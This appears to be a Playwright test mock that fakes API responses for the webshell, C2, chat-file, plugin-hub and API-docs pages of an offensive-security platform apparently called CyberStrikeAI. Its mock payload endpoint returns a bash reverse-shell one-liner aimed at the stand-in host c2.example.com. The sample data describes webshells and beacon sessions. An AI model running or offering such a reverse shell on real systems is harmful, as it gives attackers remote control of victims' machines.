/**
 * 页面组3（webshell / c2 / chat-files / plugin-hub / api-docs）Playwright mock。
 * 用法：import { installGroup3Mock } from './mock-group3.mjs';
 *       await installGroup3Mock(page);            // 含登录态与五页样例数据
 *       await installGroup3Mock(page, { 'GET /c2/sessions': {...} }); // 覆盖静态键
 * 动态路径（{id} 等）与 SSE 由模式路由处理，注册在基础 mock 之后优先匹配，
 * 未命中回落到 tests/mock.mjs 的 installMock。不连真实后端。
 */
import { installMock } from './mock.mjs';

const now = new Date().toISOString();
const minutesAgo = m => new Date(Date.now() - m * 60000).toISOString();

/* ---------------- 样例数据 ---------------- */
export const GROUP3_SAMPLE = {
  connections: [
    {
      id: 'ws1', url: 'https://target.example.com/shell.php', password: '********',
      type: 'php', method: 'post', cmdParam: 'cmd', encoding: 'utf-8', os: 'linux',
      remark: '示例 PHP 连接', project_id: 'p1'
    },
    {
      id: 'ws2', url: 'https://win.example.com/shell.aspx', password: '********',
      type: 'aspx', method: 'post', cmdParam: '', encoding: 'gbk', os: 'windows',
      remark: '示例 ASPX 连接', project_id: ''
    }
  ],
  listeners: [
    {
      id: 'l1', name: 'http-4444', type: 'http_beacon', bindHost: '0.0.0.0',
      bindPort: 4444, profileId: 'pf1', project_id: 'p1', remark: '主监听',
      status: 'running', startedAt: minutesAgo(120),
      configJson: JSON.stringify({
        callback_host: 'c2.example.com', default_sleep: 5,
        default_jitter: 20, max_concurrent_tasks: 0, allow_legacy_shell: false
      })
    },
    {
      id: 'l2', name: 'tcp-9001', type: 'tcp_reverse', bindHost: '127.0.0.1',
      bindPort: 9001, profileId: '', project_id: '', remark: '',
      status: 'stopped', startedAt: null, configJson: '{}'
    }
  ],
  profiles: [
    {
      id: 'pf1', name: '默认伪装', userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
      uris: ['/api/v1/check', '/static/app.js'], jitterMinMs: 0, jitterMaxMs: 500,
      requestHeaders: { Accept: 'text/html' }, responseHeaders: { Server: 'nginx' },
      bodyTemplate: '', createdAt: minutesAgo(1440)
    }
  ],
  sessions: [
    {
      id: 's1', hostname: 'DESKTOP-EXAMPLE', username: 'alice', os: 'windows',
      arch: 'amd64', isAdmin: false, internalIp: '10.0.0.8', externalIp: '203.0.113.8',
      status: 'active', sleepSeconds: 5, jitterPercent: 20, listenerId: 'l1',
      processName: 'explorer.exe', pid: 4321, implantUuid: 'uuid-0001',
      firstSeenAt: minutesAgo(180), lastCheckIn: minutesAgo(1), note: '示例会话',
      metadata: { build: 'mock' }
    },
    {
      id: 's2', hostname: 'web-server-01', username: 'root', os: 'linux',
      arch: 'amd64', isAdmin: true, internalIp: '10.0.0.9', externalIp: '203.0.113.9',
      status: 'sleeping', sleepSeconds: 60, jitterPercent: 10, listenerId: 'l1',
      processName: 'beacon', pid: 1234, implantUuid: 'uuid-0002',
      firstSeenAt: minutesAgo(600), lastCheckIn: minutesAgo(30), note: '', metadata: {}
    }
  ],
  tasks: [
    {
      id: 't1', sessionId: 's1', taskType: 'shell', payload: { command: 'whoami' },
      status: 'success', durationMs: 320, createdAt: minutesAgo(5),
      resultText: 'desktop-example\\alice', error: '', resultBlobPath: ''
    },
    {
      id: 't2', sessionId: 's1', taskType: 'ls', payload: { path: '.' },
      status: 'running', durationMs: null, createdAt: minutesAgo(1),
      resultText: '', error: '', resultBlobPath: ''
    }
  ],
  events: [
    {
      id: 'e1', level: 'info', category: 'session', message: '会话 s1 上线',
      sessionId: 's1', taskId: '', createdAt: minutesAgo(3)
    },
    {
      id: 'e2', level: 'warn', category: 'opsec', message: '检测到可疑心跳间隔',
      sessionId: 's2', taskId: '', createdAt: minutesAgo(20)
    },
    {
      id: 'e3', level: 'critical', category: 'listener', message: '监听器 l2 已停止',
      sessionId: '', taskId: '', createdAt: minutesAgo(60)
    }
  ],
  files: [
    {
      name: 'a-very-long-report-file-name-for-layout-check-2026.md',
      relativePath: 'reports/a-very-long-report-file-name-for-layout-check-2026.md',
      source: 'upload', conversationId: 'c1', conversationTitle: '示例对话',
      size: 2048, modifiedUnix: Math.floor(Date.now() / 1000) - 3600
    },
    {
      name: 'screenshot.png', relativePath: 'screenshot.png', source: 'workspace',
      conversationId: '', conversationTitle: '', size: 102400,
      modifiedUnix: Math.floor(Date.now() / 1000) - 7200
    },
    {
      name: 'notes.txt', relativePath: 'notes.txt', source: 'upload',
      conversationId: '_manual', conversationTitle: '', size: 128,
      modifiedUnix: Math.floor(Date.now() / 1000) - 60
    }
  ],
  folders: ['reports'],
  catalog: [
    {
      id: 'demo-plugin', title: '示例插件', summary: '一键安装的示例能力插件',
      repository: 'https://github.com/example/demo-plugin', revision: 'main',
      builtin: true, availability: 'plan_available'
    },
    {
      id: 'import-plugin', title: '待探测插件', summary: '需要探测导入的插件',
      repository: 'https://github.com/example/import-plugin', revision: '',
      builtin: false, availability: 'inspect_required'
    }
  ],
  installs: [
    {
      id: 'inst1', plugin_id: 'demo-plugin', title: '示例插件', version: '1.0.0',
      driver: 'git', observed_state: 'healthy', proxy_mode: 'port',
      repository: 'https://github.com/example/demo-plugin', last_error_code: '',
      summary: '示例插件实例', updated_at: minutesAgo(30),
      permissions: { persistentData: false, modelGateway: true, egress: [] },
      llm_bindings: [{ mode: 'follow_default', channel_id: '', concurrency: 4, rpm: 60, token_budget: 2000000 }],
      llm_declared: { bindings: [{ protocol: 'openai' }] }
    },
    {
      id: 'inst2', plugin_id: 'broken-plugin', title: '异常插件', version: '0.1.0',
      driver: 'container', observed_state: 'failed', proxy_mode: 'port',
      repository: 'https://github.com/example/broken-plugin',
      last_error_code: 'docker_daemon_unavailable', summary: '',
      updated_at: minutesAgo(90),
      permissions: { persistentData: true, modelGateway: false, egress: ['example.com'] },
      llm_bindings: [], llm_declared: { bindings: [] }
    }
  ],
  channels: [
    { id: 'ch1', name: '默认通道', protocol: 'openai', is_default: true },
    { id: 'ch2', name: '备用通道', protocol: 'anthropic', is_default: false }
  ]
};

const openapiSpec = {
  openapi: '3.0.3',
  info: { title: 'CyberStrikeAI API', version: 'mock' },
  paths: {
    '/api/projects': {
      get: {
        tags: ['projects'], summary: '项目列表', operationId: 'listProjects',
        parameters: [
          { name: 'limit', in: 'query', required: false, schema: { type: 'integer', default: 20 }, description: '返回条数' }
        ],
        responses: { 200: { description: '成功' } }
      },
      post: {
        tags: ['projects'], summary: '创建项目', operationId: 'createProject',
        requestBody: {
          required: true,
          content: { 'application/json': { schema: { type: 'object', properties: { name: { type: 'string' } } } } }
        },
        responses: { 200: { description: '成功' }, 400: { description: '参数错误' } }
      }
    },
    '/api/c2/sessions/{id}': {
      get: {
        tags: ['c2'], summary: '会话详情', operationId: 'getC2Session',
        parameters: [
          { name: 'id', in: 'path', required: true, schema: { type: 'string' }, description: '会话 ID' }
        ],
        responses: { 200: { description: '成功' }, 404: { description: '不存在' } }
      }
    },
    '/api/webshell/exec': {
      post: {
        tags: ['webshell'], summary: '执行 WebShell 命令', operationId: 'webshellExec',
        requestBody: {
          required: true,
          content: { 'application/json': { schema: { type: 'object', properties: { command: { type: 'string' } } } } }
        },
        responses: { 200: { description: '成功' } }
      }
    }
  }
};

/* ---------------- 静态键路由（覆盖基础 mock） ---------------- */
export const GROUP3_ROUTES = {
  'GET /webshell/connections': GROUP3_SAMPLE.connections,
  'GET /projects': {
    projects: [{ id: 'p1', name: '示例项目', status: 'active', created_at: now }],
    total: 1
  },
  'GET /c2/listeners': { listeners: GROUP3_SAMPLE.listeners },
  'GET /c2/profiles': { profiles: GROUP3_SAMPLE.profiles },
  'GET /c2/sessions': { sessions: GROUP3_SAMPLE.sessions, total: GROUP3_SAMPLE.sessions.length },
  'GET /c2/tasks': {
    tasks: GROUP3_SAMPLE.tasks, total: GROUP3_SAMPLE.tasks.length,
    status_counts: { success: 1, running: 1 }
  },
  'GET /c2/events': {
    events: GROUP3_SAMPLE.events, total: GROUP3_SAMPLE.events.length,
    level_counts: { info: 1, warn: 1, critical: 1 }
  },
  'GET /chat-uploads': {
    files: GROUP3_SAMPLE.files, folders: GROUP3_SAMPLE.folders,
    total: GROUP3_SAMPLE.files.length
  },
  'GET /plugins/catalog': { items: GROUP3_SAMPLE.catalog, hidden_builtins: 1 },
  'GET /plugins/installs': { items: GROUP3_SAMPLE.installs },
  'GET /plugins/llm/channels': { channels: GROUP3_SAMPLE.channels, default_channel: 'ch1' },
  'GET /plugins/runtime/probes': {
    os: 'linux', arch: 'amd64',
    drivers: {
      git: { available: true },
      release: { available: true },
      container: {
        available: false, code: 'docker_daemon_unavailable',
        guidance: '请启动 Docker 服务后重试',
        install_command: 'sudo systemctl start docker'
      }
    }
  },
  'GET /openapi/spec': openapiSpec
};

/* ---------------- 模式路由（动态路径 / SSE / 二进制） ---------------- */
const sse = events => ({
  __raw: true,
  contentType: 'text/event-stream; charset=utf-8',
  body: events.map(e => `data: ${JSON.stringify(e)}\n\n`).join('') + 'data: [DONE]\n\n'
});

export const GROUP3_PATTERNS = [
  /* webshell */
  ['POST', /^\/webshell\/connections$/, () => ({ id: 'ws-new' })],
  ['PUT', /^\/webshell\/connections\/[^/]+$/, () => ({})],
  ['DELETE', /^\/webshell\/connections\/[^/]+$/, () => ({})],
  ['GET', /^\/webshell\/connections\/[^/]+\/state$/, () => ({
    state: {
      memo: '示例备忘', commands: [{ command: 'whoami', at: minutesAgo(10) }],
      unknown_future_key: { keep: true }
    }
  })],
  ['PUT', /^\/webshell\/connections\/[^/]+\/state$/, () => ({})],
  ['GET', /^\/webshell\/connections\/[^/]+\/ai-conversations$/, () => ([
    { id: 'c1', title: '示例 AI 会话', updatedAt: minutesAgo(15), status: 'completed' }
  ])],
  ['POST', /^\/webshell\/exec$/, ({ body }) => {
    const command = String(body?.command || '');
    if (command.startsWith('echo ')) return { ok: true, output: command.slice(5), error: '' };
    if (command === 'whoami') return { ok: true, output: 'www-data', error: '' };
    return { ok: true, output: `mock output: ${command}`, error: '' };
  }],
  ['POST', /^\/webshell\/file$/, ({ body }) => {
    if (body?.action === 'list') {
      return {
        ok: true,
        output: [
          'drwxr-xr-x 2 www www 4096 Jan  1 00:00 uploads',
          '-rw-r--r-- 1 www www 1234 Jan  1 00:00 index.php',
          '-rw-r--r-- 1 www www 567 Jan  1 00:00 config.php'
        ].join('\n'),
        error: ''
      };
    }
    if (body?.action === 'read') return { ok: true, output: '<?php echo "mock";', error: '' };
    return { ok: true, output: '', error: '' };
  }],

  /* c2 */
  ['POST', /^\/c2\/listeners$/, () => ({ id: 'l-new' })],
  ['PUT', /^\/c2\/listeners\/[^/]+$/, () => ({})],
  ['DELETE', /^\/c2\/listeners\/[^/]+$/, () => ({})],
  ['POST', /^\/c2\/listeners\/[^/]+\/(start|stop)$/, () => ({})],
  ['POST', /^\/c2\/profiles$/, () => ({ id: 'pf-new' })],
  ['PUT', /^\/c2\/profiles\/[^/]+$/, () => ({})],
  ['DELETE', /^\/c2\/profiles\/[^/]+$/, () => ({})],
  ['GET', /^\/c2\/sessions\/[^/]+$/, ({ path }) => {
    const id = path.split('/').pop();
    return GROUP3_SAMPLE.sessions.find(s => s.id === id) || GROUP3_SAMPLE.sessions[0];
  }],
  ['DELETE', /^\/c2\/sessions\/[^/]+$/, () => ({})],
  ['DELETE', /^\/c2\/sessions$/, ({ body }) => ({ deleted: body?.ids?.length || 0 })],
  ['PUT', /^\/c2\/sessions\/[^/]+\/(sleep|note)$/, () => ({})],
  ['POST', /^\/c2\/sessions\/[^/]+\/tasks$/, ({ body }) => ({
    task: {
      id: 't-new', status: 'success', taskType: body?.task_type || 'shell',
      resultText: body?.payload?.command === 'whoami' ? 'desktop-example\\alice' : 'mock result',
      error: ''
    }
  })],
  ['POST', /^\/c2\/tasks$/, () => ({ task: { id: 't-new', status: 'queued' } })],
  ['GET', /^\/c2\/tasks\/[^/]+$/, ({ path }) => {
    const id = path.split('/').pop();
    const task = GROUP3_SAMPLE.tasks.find(t => t.id === id)
      || { ...GROUP3_SAMPLE.tasks[0], id };
    return { task };
  }],
  ['GET', /^\/c2\/tasks\/[^/]+\/wait$/, () => ({ task: GROUP3_SAMPLE.tasks[0] })],
  ['POST', /^\/c2\/tasks\/[^/]+\/cancel$/, () => ({})],
  ['DELETE', /^\/c2\/tasks$/, ({ body }) => ({ deleted: body?.ids?.length || 0 })],
  ['GET', /^\/c2\/tasks\/[^/]+\/result-file$/, () => ({
    __raw: true, contentType: 'application/octet-stream', body: 'mock-result',
    headers: { 'Content-Disposition': 'attachment; filename="result.bin"' }
  })],
  ['POST', /^\/c2\/files\/upload$/, () => ({ file_id: 'file-1' })],
  ['POST', /^\/c2\/payloads\/oneliner$/, ({ body }) => ({
    kind: body?.kind || 'bash', host: body?.host || 'c2.example.com', port: 4444,
    oneliner: 'bash -i >& /dev/tcp/c2.example.com/4444 0>&1'
  })],
  ['POST', /^\/c2\/payloads\/build$/, ({ body }) => ({
    payload: {
      payload_id: 'pl1', output_path: '/tmp/beacon_linux_amd64',
      os: body?.os || 'linux', arch: body?.arch || 'amd64', size_bytes: 1048576
    }
  })],
  ['GET', /^\/c2\/payloads\/[^/]+\/download$/, () => ({
    __raw: true, contentType: 'application/octet-stream', body: 'mock-beacon',
    headers: { 'Content-Disposition': 'attachment; filename="beacon_linux_amd64"' }
  })],
  ['DELETE', /^\/c2\/events$/, ({ body }) => ({ deleted: body?.ids?.length || 0 })],
  ['GET', /^\/c2\/events\/stream$/, () => sse([
    {
      id: 'e-live', level: 'info', category: 'task', message: '实时事件示例',
      sessionId: 's1', taskId: 't1', createdAt: now
    }
  ])],

  /* chat-files */
  ['POST', /^\/chat-uploads$/, () => ({ absolutePath: '/tmp/mock-upload' })],
  ['DELETE', /^\/chat-uploads$/, () => ({})],
  ['POST', /^\/chat-uploads\/mkdir$/, () => ({})],
  ['GET', /^\/chat-uploads\/content$/, () => ({ content: '# 示例文件\n\nmock content', revision: 'rev-1' })],
  ['PUT', /^\/chat-uploads\/content$/, () => ({ revision: 'rev-2' })],
  ['PUT', /^\/chat-uploads\/rename$/, () => ({})],
  ['GET', /^\/chat-uploads\/path$/, ({ url }) => ({
    absolutePath: `/tmp/chat-uploads/${url.searchParams.get('path') || ''}`
  })],
  ['GET', /^\/chat-uploads\/download$/, () => ({
    __raw: true, contentType: 'text/plain; charset=utf-8', body: 'mock file content',
    headers: { 'Content-Disposition': 'attachment; filename="mock.txt"' }
  })],
  ['GET', /^\/chat-uploads\/export$/, () => ({
    __raw: true, contentType: 'application/zip', body: 'mock-zip',
    headers: { 'Content-Disposition': 'attachment; filename="chat-files-export.zip"' }
  })],

  /* plugin-hub */
  ['POST', /^\/plugins\/catalog$/, () => ({ item: GROUP3_SAMPLE.catalog[0] })],
  ['POST', /^\/plugins\/catalog\/restore$/, () => ({})],
  ['DELETE', /^\/plugins\/catalog\/[^/]+$/, () => ({})],
  ['POST', /^\/plugins\/imports\/inspect$/, ({ body }) => ({
    id: 'insp1',
    inspection: {
      repository: body?.repository || 'https://github.com/example/demo-plugin',
      candidates: ['git'],
      manifest: null
    }
  })],
  ['POST', /^\/plugins\/install-plans$/, () => ({
    plan: { id: 'plan1', plugin_id: 'demo-plugin', driver: 'git', isolation: 'standard' },
    plan_digest: 'digest-1',
    can_confirm: true,
    driver_probe: { available: true },
    manifest: {
      metadata: { id: 'demo-plugin', title: '示例插件' },
      llm: { bindings: [{ protocol: 'openai' }] }
    }
  })],
  ['POST', /^\/plugins\/installs$/, () => ({
    id: 'op1', kind: 'install', status: 'queued', install_id: 'inst1'
  })],
  ['GET', /^\/plugins\/installs\/[^/]+$/, ({ path }) => {
    const id = path.split('/').pop();
    return GROUP3_SAMPLE.installs.find(i => i.id === id) || GROUP3_SAMPLE.installs[0];
  }],
  ['POST', /^\/plugins\/installs\/[^/]+\/operations$/, ({ body }) => ({
    id: 'op2', kind: body?.kind || 'start', status: 'succeeded', install_id: 'inst1'
  })],
  ['GET', /^\/plugins\/operations\/[^/]+$/, () => ({
    id: 'op1', kind: 'install', status: 'succeeded', install_id: 'inst1'
  })],
  ['GET', /^\/plugins\/installs\/[^/]+\/logs$/, ({ request }) => {
    const accept = request.headers().accept || '';
    if (accept.includes('text/event-stream')) {
      return sse([{ created_at: now, line: 'plugin live log line' }]);
    }
    return {
      items: [
        { created_at: minutesAgo(5), line: 'plugin started' },
        { created_at: minutesAgo(4), line: 'health check ok' }
      ],
      next_cursor: 2
    };
  }],
  ['POST', /^\/plugins\/installs\/[^/]+\/embed-sessions$/, () => ({
    action: '/api/plugins/embed/mock', ticket: 'mock-ticket'
  })],
  ['PATCH', /^\/plugins\/installs\/[^/]+\/llm$/, () => ({ restart_required: true })]
];

/**
 * 安装组3 mock：先装基础 mock（含登录态与静态键覆盖），
 * 再注册模式路由（后注册优先匹配），未命中回落基础 mock。
 */
export async function installGroup3Mock(page, overrides = {}, options = {}) {
  // patternsOnly：静态键已由 mock-all 合并进基础层，只注册模式路由。
  if (!options.patternsOnly) {
    await installMock(page, { ...GROUP3_ROUTES, ...overrides }, options);
  }
  page.__group3Requests = [];
  await page.route('**/api/**', async route => {
    const request = route.request();
    const url = new URL(request.url());
    const path = url.pathname.replace(/^\/api/, '');
    const hit = GROUP3_PATTERNS.find(([method, pattern]) =>
      method === request.method() && pattern.test(path));
    if (!hit) {
      await route.fallback();
      return;
    }
    page.__group3Requests.push(`${request.method()} ${path}`);
    let body = null;
    try { body = request.postDataJSON(); } catch { body = null; }
    const result = await hit[2]({ route, request, url, path, body });
    if (result === undefined) {
      await route.fallback();
      return;
    }
    if (result && typeof result === 'object' && result.__raw) {
      await route.fulfill({
        status: result.status || 200,
        contentType: result.contentType || 'application/json; charset=utf-8',
        headers: result.headers || {},
        body: typeof result.body === 'string' ? result.body : JSON.stringify(result.body ?? {})
      });
      return;
    }
    await route.fulfill({
      status: 200,
      contentType: 'application/json; charset=utf-8',
      body: JSON.stringify(result)
    });
  });
}
